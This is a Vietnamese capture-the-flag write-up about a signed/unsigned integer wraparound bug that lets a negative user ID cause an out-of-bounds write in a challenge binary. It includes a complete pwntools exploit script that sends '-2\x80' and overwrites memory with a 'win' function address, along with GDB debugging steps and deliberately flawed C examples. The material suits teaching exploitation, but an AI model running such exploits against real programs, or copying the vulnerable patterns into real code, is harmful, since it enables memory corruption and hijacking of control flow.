# WRITEUP – VULN: SIGNED/UNSIGNED INTEGER, INTEGER WRAPAROUND & OUT-OF-BOUNDS WRITE

## 1. Tổng quan challenge

Challenge khai thác một lỗi xử lý chỉ số người dùng trong chương trình.

Thay vì nhập một ID hợp lệ, ta có thể nhập một giá trị âm như `-2`. Do cách chương trình xử lý kiểu dữ liệu số nguyên và tính toán địa chỉ, giá trị này có thể khiến chương trình truy cập vùng nhớ nằm ngoài mảng `users`.

Từ đó, ta tận dụng lỗi ghi ngoài giới hạn (Out-of-Bounds Write) để ghi dữ liệu đến một địa chỉ khác trong bộ nhớ.

Các kỹ thuật chính:

1. Integer Conversion: chuyển đổi giữa số nguyên có dấu và không dấu.
2. Integer Wraparound: phép toán số nguyên bị tràn theo modulo.
3. Out-of-Bounds Write: ghi dữ liệu ngoài giới hạn mảng.
4. Input Parsing: kết hợp `scanf()` và `read()` để kiểm soát luồng input.
5. Little Endian: ghi địa chỉ bằng `p64()`.
6. GOT/Control-Flow Hijacking: tùy thuộc vào địa chỉ và vị trí ghi thực tế của binary.

---

## 2. Phân tích chương trình

### 2.1. Xác định luồng chương trình

Khi chạy chương trình, ta thấy chương trình yêu cầu tạo user trước:

```text
First, create a user.
```

Sau đó mới xuất hiện menu và cho phép lựa chọn chức năng.

Điểm cần chú ý là chức năng tạo user nhận ID và sau đó nhận thêm dữ liệu `name`.

Ta cần tìm hiểu:

- ID được đọc bằng hàm nào?
- ID có kiểu dữ liệu gì?
- Chương trình sử dụng ID để tính toán địa chỉ như thế nào?
- Dữ liệu `name` được ghi vào đâu?
- Có kiểm tra ID nằm trong giới hạn mảng hay không?

Đây là những câu hỏi quan trọng để xác định lỗi.

### 2.2. Dạng lỗi cần tìm

Một đoạn code có thể có cấu trúc tương tự:

```c
unsigned long id;

scanf("%lu", &id);

char *destination = (char *)users + id * 0x50;

read(0, destination, size);
```

Đây là ví dụ minh họa cơ chế, không phải khẳng định source code của challenge giống hệt đoạn này.

Ta cần đặc biệt chú ý hai thao tác:

```c
scanf("%lu", &id);
```

và:

```c
destination = users + id * 0x50;
```

Nếu không có kiểm tra giới hạn ID, người dùng có thể kiểm soát phép tính địa chỉ.

---

## 3. Phân tích lỗi signed và unsigned

Đây là phần quan trọng nhất của challenge.

### 3.1. Phân biệt long và unsigned long

Trên Linux x86-64 sử dụng mô hình LP64:

| Kiểu dữ liệu | Kích thước | Phạm vi |
|---|---:|---|
| `int` | 4 byte | Có dấu |
| `unsigned int` | 4 byte | Không dấu |
| `long` | 8 byte | Có dấu |
| `unsigned long` | 8 byte | Không dấu |
| `long long` | 8 byte | Có dấu |
| `unsigned long long` | 8 byte | Không dấu |

Với `long`:

```c
long id = -2;
```

Giá trị vẫn là số âm.

Với `unsigned long`:

```c
unsigned long id = -2;
```

Giá trị được biểu diễn theo kiểu không dấu.

Trên hệ thống 64-bit:

\[
2^{64}-2 = 18446744073709551614
\]

Do đó, giá trị bit của `-2` khi được chuyển sang `unsigned long` tương ứng với:

```text
0xfffffffffffffffe
```

### 3.2. Vì sao nhập -2 vẫn có thể được chấp nhận?

Ví dụ:

```c
unsigned long id;
scanf("%lu", &id);
```

Ta có thể nhập:

```text
-2
```

Conversion `%lu` đọc một số nguyên theo dạng unsigned long. Dấu âm vẫn có thể xuất hiện trong chuỗi đầu vào; kết quả chuyển đổi được biểu diễn theo kiểu unsigned.

Trên máy 64-bit, kết quả tương ứng:

```text
0xfffffffffffffffe
```

Điểm cần nhớ:

**Không phải cứ khai báo unsigned là chương trình sẽ từ chối số âm.**

Ta phải xem cách nhập và cách chuyển đổi dữ liệu.

### 3.3. Integer wraparound

Giả sử mảng `users` bắt đầu tại:

```text
users = 0x4040e0
```

Mỗi phần tử có kích thước:

```text
stride = 0x50 = 80 bytes
```

Chương trình tính địa chỉ:

```c
destination = users + id * 0x50;
```

Khi nhập `id = -2`, ta có:

\[
id = 2^{64}-2
\]

Phép nhân:

\[
id \times 80
\]

Được tính theo modulo \(2^{64}\) nếu phép toán diễn ra trên kiểu unsigned 64-bit:

\[
(2^{64}-2)\times80 \pmod {2^{64}}
\]

\[
= -160 \pmod {2^{64}}
\]

Do đó:

\[
destination = users - 160
\]

Nếu `users = 0x4040e0`:

\[
destination = 0x4040e0 - 0xa0
\]

\[
destination = 0x404040
\]

Như vậy, thay vì ghi vào một phần tử của mảng, chương trình có thể ghi đến vùng nhớ nằm trước mảng `users`.

Đây chính là ý tưởng khai thác Integer Wraparound kết hợp Out-of-Bounds Write.

**Lưu ý:** Đây là phép tính địa chỉ ở mức máy và phụ thuộc vào kiểu dữ liệu, phép ép kiểu và cách compiler tạo mã. Pointer arithmetic đi ra ngoài object trong C có thể là undefined behavior; không nên chỉ nhìn công thức mà bỏ qua disassembly thực tế.

---

## 4. Vì sao chọn ID âm thay vì ID lớn thông thường?

Thông thường, khi nhìn thấy:

```c
destination = users + id * 0x50;
```

Ta sẽ nghĩ đến việc nhập một ID lớn để truy cập vùng nhớ phía sau mảng.

Nhưng nhập số âm có một lợi thế: nó cho phép tính địa chỉ lùi về phía trước mảng.

Ví dụ:

```text
users = 0x4040e0
```

Nếu chọn:

```text
id = -1
```

Thì địa chỉ đích có thể là:

```text
users - 0x50
```

Nếu chọn:

```text
id = -2
```

Thì địa chỉ đích có thể là:

```text
users - 0xa0
```

Ta có thể lựa chọn ID phù hợp để đưa phép tính đến vùng nhớ mong muốn.

Đây là kỹ thuật thường gặp trong các bài Pwn có:

- Mảng struct.
- Index không được kiểm tra.
- Phép nhân ID với kích thước struct.
- Chuyển đổi signed/unsigned.
- Ghi dữ liệu qua con trỏ được tính từ ID.

---

## 5. Phân tích input đặc biệt: `-2\x80`

Exploit sử dụng:

```python
p.send(b'-2\x80')
```

Đây là một chi tiết quan trọng.

Ta cần phân biệt hai loại input:

### 5.1. scanf – đọc dữ liệu có định dạng

Ví dụ:

```c
scanf("%lu", &id);
```

`scanf` đọc chuỗi số theo định dạng đã chỉ định.

Khi gặp một ký tự không thuộc phần số hợp lệ, quá trình chuyển đổi có thể dừng lại.

Trong trường hợp này:

```text
-2\x80
```

Phần `-2` có thể được chuyển đổi thành số nguyên, còn `0x80` không thuộc phần biểu diễn số thập phân.

### 5.2. read – đọc dữ liệu thô

Ví dụ:

```c
read(0, destination, size);
```

Khác với `scanf`, `read()` không phân tích chuỗi số.

Nó đọc các byte thô từ stdin.

Byte:

```text
0x80
```

không phải ký tự kết thúc chuỗi và cũng không phải newline.

Nếu byte này còn nằm trong luồng input khi chương trình chuyển sang `read()`, nó có thể trở thành byte đầu tiên được đọc bởi `read()`.

Đó là lý do ta sử dụng:

```python
p.send(b'-2\x80')
```

Thay vì:

```python
p.sendline(b'-2')
```

### 5.3. Vì sao cần chú ý khi kết hợp scanf và read?

Có một vấn đề quan trọng: `scanf()` thường sử dụng bộ đệm của `stdio`, trong khi `read()` làm việc trực tiếp với file descriptor.

Việc trộn hai kiểu đọc trên cùng stdin có thể khiến byte còn lại bị giữ trong bộ đệm của `stdio`, thay vì còn nằm trong kernel buffer để `read()` lấy được.

Vì vậy, không thể mặc định rằng `0x80` chắc chắn sẽ được `read()` nhận.

Cần kiểm tra thực tế bằng GDB:

- Sau `scanf`, chương trình đã đọc đến byte nào?
- Byte `0x80` còn trong stdin hay đã bị stdio buffer lấy trước?
- Lệnh `read()` nhận được chính xác những byte nào?

Đây là lý do phải debug luồng input thay vì chỉ suy luận từ Python script.

---

## 6. Phân tích payload

Exploit sử dụng:

```python
payload = p64(system_got_value) + p64(win)
```

Trong script:

```python
system_got_value = 0x401080
win = 0x4012b6
```

### 6.1. p64() là gì?

`p64()` chuyển một số nguyên thành 8 byte theo định dạng little endian.

Ví dụ:

```python
p64(0x4012b6)
```

Tạo ra các byte:

```text
b6 12 40 00 00 00 00 00
```

Trên kiến trúc x86-64, địa chỉ được lưu theo little endian.

### 6.2. Payload gồm hai qword

```python
payload = p64(system_got_value) + p64(win)
```

Payload có tổng cộng 16 byte:

```text
[ 8 byte địa chỉ thứ nhất ][ 8 byte địa chỉ thứ hai ]
```

Ý nghĩa chính xác của hai qword phụ thuộc vào địa chỉ đích và cách chương trình sử dụng dữ liệu sau khi ghi.

Không nên chỉ dựa vào tên biến `system_got_value` để kết luận `0x401080` là `system@GOT`.

Để xác minh:

```bash
readelf -rW ./vuln
objdump -R ./vuln
objdump -d -j .plt ./vuln
```

- `readelf -rW`: xem relocation.
- `objdump -R`: xem các relocation động.
- `objdump -d -j .plt`: xem các stub trong PLT.

Địa chỉ GOT thường nằm trong vùng dữ liệu như `.got` hoặc `.got.plt`; PLT là vùng code chứa các stub gọi hàm.

Cần đối chiếu địa chỉ thực tế với relocation trước khi gọi nó là GOT.

---

## 7. Exploit script hoàn chỉnh

Đây là script bạn đã chạy thành công:

```python
#!/usr/bin/env python3
from pwn import *

context.arch = 'amd64'
context.log_level = 'debug'

p = process('./vuln')

win = 0x4012b6
system_got_value = 0x401080

# 1. Create user
p.recvuntil(b'First, create a user.\n')
p.sendline(b'duy')

# 2. Chọn Create User
p.recvuntil(b'Input your choice:')
p.sendline(b'1')

# 3. Nhập ID -2, dùng byte 0x80 làm delimiter
p.send(b'-2\x80')

# 4. Chờ chương trình yêu cầu nhập name
p.recvuntil(b"name:")

# 5. Payload
payload = p64(system_got_value) + p64(win)
p.send(payload)

p.interactive()
```

### Giải thích từng bước

**Bước 1 – Khởi tạo process**

```python
p = process('./vuln')
```

Chạy binary local.

**Bước 2 – Tạo user ban đầu**

```python
p.recvuntil(b'First, create a user.\n')
p.sendline(b'duy')
```

Đợi đúng prompt rồi gửi tên user.

**Bước 3 – Chọn chức năng tạo user**

```python
p.recvuntil(b'Input your choice:')
p.sendline(b'1')
```

Chọn chức năng số 1.

**Bước 4 – Gửi ID âm và byte delimiter**

```python
p.send(b'-2\x80')
```

Mục tiêu là khiến phần nhập số xử lý `-2`, đồng thời kiểm soát byte tiếp theo trong luồng input.

**Bước 5 – Đợi chương trình yêu cầu name**

```python
p.recvuntil(b"name:")
```

Đảm bảo chương trình đã đi đến bước nhận dữ liệu tiếp theo.

**Bước 6 – Gửi payload**

```python
payload = p64(system_got_value) + p64(win)
p.send(payload)
```

Gửi 16 byte dữ liệu để kích hoạt lỗi ghi ngoài giới hạn.

**Bước 7 – Tương tác với process**

```python
p.interactive()
```

Nếu luồng khai thác thành công và chương trình chuyển sang shell, ta có thể tương tác trực tiếp.

---

## 8. Debug thực chiến bằng GDB / pwndbg

Khi gặp challenge dạng này, không nên chỉ chạy exploit và hy vọng nó hoạt động. Cần xác minh từng bước.

### 8.1. Kiểm tra binary

```bash
checksec --file=./vuln
file ./vuln
```

Trong GDB:

```gdb
pwndbg> checksec
pwndbg> info functions
pwndbg> info variables
```

Mục tiêu:

- Xác định kiến trúc.
- Kiểm tra PIE.
- Kiểm tra RELRO.
- Tìm các hàm có liên quan đến nhập dữ liệu.
- Tìm biến global và mảng user.

### 8.2. Tìm hàm nhập ID

```gdb
pwndbg> disassemble create_user
```

Tên hàm thực tế có thể khác.

Tìm các lệnh gọi:

```asm
call   __isoc99_scanf
```

hoặc:

```asm
call   read
```

Kiểm tra format string mà `scanf` sử dụng.

Đây là điểm quan trọng để phân biệt:

```c
scanf("%ld", &id);
```

với:

```c
scanf("%lu", &id);
```

Không được kết luận kiểu dữ liệu chỉ dựa trên việc người dùng nhập được số âm.

### 8.3. Đặt breakpoint trước và sau phép tính địa chỉ

```gdb
pwndbg> disassemble create_user
pwndbg> break *ADDRESS
pwndbg> run
```

Sau khi nhập ID:

```gdb
pwndbg> info registers
pwndbg> p/x $rax
pwndbg> p/x $rbx
pwndbg> p/x $rdi
pwndbg> p/x $rsi
pwndbg> p/x $rdx
```

Các thanh ghi cần chú ý phụ thuộc vào calling convention và cách compiler tạo mã.

Trên Linux x86-64, khi gọi hàm:

| Thanh ghi | Đối số |
|---|---|
| RDI | Đối số 1 |
| RSI | Đối số 2 |
| RDX | Đối số 3 |
| RCX | Đối số 4 |
| R8 | Đối số 5 |
| R9 | Đối số 6 |

Nếu chương trình gọi `read(0, destination, size)`, ta thường quan tâm:

- `RDI`: file descriptor.
- `RSI`: địa chỉ buffer.
- `RDX`: số byte muốn đọc.

Có thể kiểm tra:

```gdb
pwndbg> p/x $rsi
pwndbg> x/32gx $rsi
```

### 8.4. Kiểm tra vùng nhớ trước khi ghi

```gdb
pwndbg> x/40gx 0x404000
```

Sau khi chương trình thực hiện lệnh ghi:

```gdb
pwndbg> x/40gx 0x404000
```

So sánh trước và sau để biết chính xác byte nào đã bị thay đổi.

### 8.5. Kiểm tra nội dung payload

Nếu buffer nhận dữ liệu bắt đầu tại địa chỉ `DEST`:

```gdb
pwndbg> x/16bx DEST
pwndbg> x/2gx DEST
```

Dùng `x/16bx` để xem từng byte.

Dùng `x/2gx` để xem hai qword.

Đây là cách xác minh payload có bị lệch một byte bởi `0x80` hay không.

---

## 9. Các lỗi liên quan đến long / unsigned long cần nhận diện

Đây là nhóm lỗi rất đáng chú ý khi làm Pwn.

### 9.1. Unsigned nhận giá trị âm

Ví dụ:

```c
unsigned long index;
scanf("%lu", &index);
```

Input:

```text
-1
```

Có thể tạo ra giá trị:

```text
0xffffffffffffffff
```

Nếu sử dụng trực tiếp làm index hoặc tính địa chỉ, chương trình có thể truy cập vùng nhớ không mong muốn.

### 9.2. Signed chuyển sang unsigned

Ví dụ:

```c
long index = -1;
unsigned long offset = index * 0x50;
```

Khi phép toán được thực hiện trong kiểu unsigned, giá trị âm có thể chuyển thành một số unsigned rất lớn.

Cần xem chính xác kiểu của từng toán hạng và kiểu kết quả.

### 9.3. Kiểm tra giới hạn sai thứ tự

Ví dụ lỗi:

```c
unsigned long index;
scanf("%lu", &index);

if (index < 0 || index >= MAX_USERS)
    return;

access_user(index);
```

Điều kiện:

```c
index < 0
```

không bao giờ đúng vì `index` là unsigned.

Đây là dấu hiệu rất đáng chú ý khi đọc source.

### 9.4. So sánh signed và unsigned

Ví dụ:

```c
long a = -1;
unsigned long b = 10;

if (a < b) {
    // ...
}
```

Trong phép so sánh giữa signed và unsigned cùng độ rộng, giá trị signed có thể được chuyển sang unsigned theo usual arithmetic conversions.

Vì vậy, kết quả so sánh có thể không giống suy nghĩ ban đầu.

### 9.5. Integer overflow khi nhân kích thước

Ví dụ:

```c
unsigned long size = count * sizeof(struct user);
```

Nếu `count` quá lớn, phép nhân có thể wraparound.

Điều này thường xuất hiện trong:

- Tính kích thước malloc.
- Tính offset trong mảng.
- Tính vị trí buffer.
- Copy dữ liệu theo số lượng phần tử.

### 9.6. Nhầm lẫn giữa %d, %ld, %u, %lu

| Format | Kiểu tương ứng |
|---|---|
| `%d` | `int` |
| `%u` | `unsigned int` |
| `%ld` | `long` |
| `%lu` | `unsigned long` |
| `%lld` | `long long` |
| `%llu` | `unsigned long long` |

Lưu ý: truyền con trỏ sai kiểu cho `scanf` là undefined behavior.

Ví dụ:

```c
long id;
scanf("%lu", &id);
```

Đây là mismatch giữa format và kiểu con trỏ. Không nên coi đây là một cách chuyển đổi hợp lệ.

---

## 10. Những hàm và dấu hiệu cần chú ý khi reverse binary

### Nhóm hàm nhập dữ liệu

```c
scanf()
fscanf()
sscanf()
read()
recv()
gets()
fgets()
getline()
strtol()
strtoul()
atoi()
atol()
```

Cần chú ý:

- Có kiểm tra giá trị trả về không?
- Có giới hạn kích thước không?
- Có kiểm tra dấu âm không?
- Có kiểm tra giới hạn index không?
- Có trộn `scanf` với `read` không?
- Có dùng hàm chuyển đổi số nhưng bỏ qua lỗi overflow không?

### Nhóm hàm cấp phát và tính toán kích thước

```c
malloc()
calloc()
realloc()
memcpy()
memmove()
memset()
```

Cần kiểm tra:

- Số lượng phần tử.
- Kích thước từng phần tử.
- Phép nhân số lượng với kích thước.
- Kiểu dữ liệu của biến lưu size.
- Có thể tạo ra số âm hoặc số unsigned quá lớn không?

### Nhóm thao tác mảng và con trỏ

```c
array[index]
ptr + index
ptr[index]
users + id * sizeof(struct user)
```

Đây là các biểu thức cần kiểm tra kỹ khi reverse.

---

## 11. Checklist nhận diện challenge dạng này

Khi gặp một bài Pwn có chức năng nhập ID, hãy làm theo thứ tự:

1. Tìm hàm nhận ID.
2. Xác định kiểu biến: `int`, `long`, `unsigned long`...
3. Xác định format string của `scanf`.
4. Tìm biểu thức tính địa chỉ từ ID.
5. Xác định kích thước mỗi phần tử.
6. Kiểm tra có giới hạn `index` hay không.
7. Thử các giá trị `-1`, `-2`, `0`, `1` và giá trị lớn.
8. Tính địa chỉ đích theo modulo nếu phép toán unsigned.
9. Xác định vùng nhớ đích có thể ghi được hay không.
10. Tìm dữ liệu hoặc con trỏ quan trọng trong vùng nhớ đó.
11. Kiểm tra hàm nào được gọi tiếp theo để kích hoạt tác động của việc ghi.
12. Dùng GDB xác nhận địa chỉ buffer và nội dung sau khi ghi.

---

## 12. Kết luận – Kỹ thuật cần ghi nhớ

Điểm cốt lõi của challenge không nằm ở việc nhập một ID âm đơn thuần, mà nằm ở chuỗi vấn đề:

```text
Input số âm
    |
    v
Unsigned conversion
    |
    v
Integer wraparound
    |
    v
Tính địa chỉ ngoài mảng
    |
    v
Out-of-Bounds Write
    |
    v
Ghi dữ liệu vào vùng nhớ mục tiêu
    |
    v
Kích hoạt luồng điều khiển phù hợp
```

Ba câu hỏi quan trọng nhất khi gặp dạng bài này:

**1. Biến ID có kiểu gì?**

Phải phân biệt `long` với `unsigned long`.

**2. Địa chỉ được tính như thế nào?**

Phải tính cả kiểu dữ liệu, kích thước phần tử và phép toán modulo.

**3. Sau khi ghi được dữ liệu, chương trình sẽ sử dụng vùng nhớ đó như thế nào?**

Ghi được một địa chỉ quan trọng chưa đủ. Ta còn cần tìm đường thực thi có thể sử dụng giá trị đã bị thay đổi.

Đây là dạng lỗi nên ghi nhớ vì nó có thể xuất hiện trong các challenge quản lý user, quản lý struct, menu nhập ID, mảng động và các chương trình tính offset từ input người dùng.
